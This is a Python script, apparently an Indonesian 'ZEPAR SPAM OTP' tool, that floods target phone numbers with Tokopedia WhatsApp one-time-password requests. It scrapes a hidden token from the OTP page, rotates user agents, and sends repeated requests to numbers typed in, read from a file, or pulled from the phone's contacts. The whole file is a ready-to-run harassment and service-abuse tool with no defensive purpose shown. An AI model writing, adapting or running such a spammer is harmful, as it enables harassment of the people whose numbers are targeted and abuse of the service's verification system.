#!/usr/bin/python
import requests,random,json,time,sys,os,re

# -----------------------------------------------------------
# Name: ZEPAR SPAM OTP
# Feature: Tokopedia Only
# Full Rebrand by eyeGPT
# ---------------------------------------------------------------

# -----------------------WARNA----------------------------
p = '\x1b[0m'
m = '\x1b[91m'
h = '\x1b[92m'
k = '\x1b[93m'
b = '\x1b[94m'
u = '\x1b[95m'
bm = '\x1b[96m'
bgm = '\x1b[41m'
bgp = '\x1b[47m'
res = '\x1b[40m'
# -------------------------------------------------------

class ZeparSpam:
    def __init__(self, nomer):
        self.nomer = nomer
        
    def tokped_spam(self):
        rands = random.choice(open('ua.txt').readlines()).split('\n')[0]
        kirim = {
            'User-Agent': rands,
            'Accept-Encoding': 'gzip, deflate',
            'Connection': 'keep-alive',
            'Origin': 'https://accounts.tokopedia.com',
            'Accept': 'application/json, text/javascript, */*; q=0.01',
            'X-Requested-With': 'XMLHttpRequest',
            'Content-Type': 'application/x-www-form-urlencoded; charset=UTF-8'
        }
        regist = requests.get('https://accounts.tokopedia.com/otp/c/page?otp_type=116&msisdn=' + self.nomer + '&ld=https%3A%2F%2Faccounts.tokopedia.com%2Fregister%3Ftype%3Dphone%26phone%3D{}%26status%3DeyJrIjp0cnVlLCJtIjp0cnVlLCJzIjpmYWxzZSwiYm90IjpmYWxzZSwiZ2MiOmZhbHNlfQ%253D%253D', headers=kirim).text
        Token = re.search(r'\<input\ id=\"Token\"\ value=\"(.*?)\"\ type\=\"hidden\"\>', regist).group(1)
        formulir = {
            "otp_type": "116",
            "msisdn": self.nomer,
            "tk": Token,
            "email": '',
            "original_param": "",
            "user_id": "",
            "signature": "",
            "number_otp_digit": "6"
        }
        req = requests.post('https://accounts.tokopedia.com/otp/c/ajax/request-wa', headers=kirim, data=formulir).text
        if 'Anda sudah melakukan 3 kali pengiriman kode' in req:
            return f'\x1b[91m[ZEPAR] Tokped {self.nomer} \x1b[91mFAIL!'
        else:
            return f'\x1b[92m[ZEPAR] Tokped {self.nomer} {h}SUCCESS!'

def lanjut():
    while True:
        pilih = str(input(k + '\tIngin lanjut? y/n : ' + h))
        if pilih.lower() == 'y':
            menu_serangan()
        elif pilih.lower() == 'n':
            print(p)
            break
        else:
            continue

def dari_file():
    nama_file = str(input(k + '\tNama file : ' + h))
    if nama_file in os.listdir(os.getcwd()):
        daftar_nomor = open(nama_file, 'r').readlines()
        total_spam = int(input(k + '\tTotal spam per nomor : ' + h))
        jeda = int(input(k + '\tJeda (detik) : ' + h))
        for _ in range(total_spam):
            for line in daftar_nomor:
                nomor_target = line.split('\n')[0]
                if nomor_target:
                    penyerang = ZeparSpam(nomor_target)
                    print('\t' + penyerang.tokped_spam())
                    time.sleep(jeda)
        lanjut()
    else:
        print(m + f'\tFile {nama_file} tidak ditemukan')

def nomor_tunggal():
    nomor_target = str(input(k + '\tNomor target : ' + h))
    total_spam = int(input(k + '\tTotal spam : ' + h))
    jeda = int(input(k + '\tJeda (detik) : ' + h))
    for _ in range(total_spam):
        penyerang = ZeparSpam(nomor_target)
        print('\t' + penyerang.tokped_spam())
        time.sleep(jeda)
    lanjut()

def banyak_nomor():
    daftar_nomor = []
    jumlah_target = int(input(k + '\tJumlah nomor : ' + h))
    for i in range(jumlah_target):
        daftar_nomor.append(str(input(k + f'\tNomor ke-{i+1} : ' + h)))
    total_spam = int(input(k + '\tTotal spam per nomor : ' + h))
    jeda = int(input(k + '\tJeda (detik) : ' + h))
    for _ in range(total_spam):
        for nomor_target in daftar_nomor:
            penyerang = ZeparSpam(nomor_target)
            print('\t' + penyerang.tokped_spam())
        time.sleep(jeda)
    lanjut()

def dari_kontak():
    os.system('termux-contact-list > .kontak_zepar')
    kontak = json.loads(open('.kontak_zepar', 'r').read())
    for idx, org in enumerate(kontak):
        print(m + str(idx + 1) + ' ' + k + org['name'])
    pilihan = int(input(u + '\tPilih nomor > ' + h)) - 1
    nomor_target = kontak[pilihan]['number']
    jeda = int(input(u + '\tJeda (detik) > ' + h))
    for _ in range(int(input(u + '\tTotal spam : ' + h))):
        penyerang = ZeparSpam(nomor_target)
        print('\t' + penyerang.tokped_spam())
        time.sleep(jeda)
    lanjut()

def banner():
    os.system('clear')
    return f'''
{b}╔════════════════════════════════════╗
{b}║{h}       Z E P A R   S P A M   O T P       {b}║
{b}║{k}          Tokopedia Killer            {b}║
{b}╠════════════════════════════════════╣
{b}║{u}  Created by : eyeGPT               {b}║
{b}║{u}  Type       : OTP Spammer          {b}║
{b}║{u}  Target     : Tokopedia Only       {b}║
{b}╚════════════════════════════════════╝
{p}'''

def menu_utama():
    print(banner())
    print(b + '╔════════════════════════════════════╗')
    print(b + '║' + h + '            MENU UTAMA              ' + b + '║')
    print(b + '╠════════════════════════════════════╣')
    print(b + '║' + m + ' 1' + bm + ' > Nomor Tunggal                ' + b + '║')
    print(b + '║' + m + ' 2' + bm + ' > Banyak Nomor                  ' + b + '║')
    print(b + '║' + m + ' 3' + bm + ' > Dari File                     ' + b + '║')
    print(b + '║' + m + ' 4' + bm + ' > Dari Kontak (Termux)          ' + b + '║')
    print(b + '║' + m + ' 0' + bm + ' > Kembali                       ' + b + '║')
    print(b + '╚════════════════════════════════════╝')
    pilih = str(input(b + '╚> ' + m + 'Pilih' + u + ' ▸ ' + h))
    if pilih == '1':
        nomor_tunggal()
    elif pilih == '2':
        banyak_nomor()
    elif pilih == '3':
        dari_file()
    elif pilih == '4':
        dari_kontak()
    elif pilih == '0':
        menu_serangan()
    else:
        print(m + '             Pilihan salah')
        time.sleep(2)
        menu_utama()

def menu_serangan():
    print(banner())
    print(b + '╔════════════════════════════════════╗')
    print(b + '║' + h + '          ZEPAR READY              ' + b + '║')
    print(b + '╠════════════════════════════════════╣')
    print(b + '║' + m + ' 1' + bm + ' > Mulai Spam Tokopedia         ' + b + '║')
    print(b + '║' + m + ' 0' + bm + ' > Keluar                       ' + b + '║')
    print(b + '╚════════════════════════════════════╝')
    while True:
        pilih = str(input(b + '╚> ' + m + 'Pilih' + u + ' ▸ ' + h))
        if pilih == '1':
            menu_utama()
            break
        elif pilih == '0':
            sys.exit()
        else:
            print(m + '             Pilihan salah')
            continue

if __name__ == '__main__':
    menu_serangan()